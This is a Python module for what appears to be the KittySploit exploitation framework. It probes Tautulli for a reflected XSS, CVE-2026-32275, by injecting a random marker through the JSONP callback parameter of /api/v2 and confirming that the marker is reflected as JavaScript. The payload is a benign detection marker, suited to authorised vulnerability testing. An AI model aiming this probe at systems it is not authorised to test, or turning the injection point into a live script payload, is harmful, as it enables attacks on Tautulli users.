#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-32275 — Tautulli JSONP callback XSS reflection."""

from __future__ import annotations

import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Tautulli CVE-2026-32275 JSONP XSS probe",
        "description": "Uses attacker-controlled callback name in /api/v2 docs JSONP.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-32275"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-32275"],
        "tags": ["tautulli", "xss", "cve-2026-32275", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["risk_signals"],
            "chain": {
                "suggested_followups": ["scanner/http/tautulli_cve_2026_32275_detect"],
            },
        },
    }

    def run(self):
        marker = f"kitty{secrets.token_hex(3)}"
        r = self.http_request(
            "GET",
            f"/api/v2?cmd=docs&callback={marker}(1)",
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("JSONP request failed")
            return False
        body = r.text or ""
        ct = str(r.headers.get("Content-Type", "")).lower()
        if f'{marker}(1)({{"response":' not in body:
            print_error("Callback wrapper missing")
            return False
        if '"result": "success"' not in body:
            print_error("Unexpected JSONP body")
            return False
        if "javascript" not in ct:
            print_error("Not JS content-type")
            return False
        print_success("Tautulli JSONP XSS reflection confirmed")
        self.set_info(severity="medium", cve="CVE-2026-32275", marker=marker)
        return True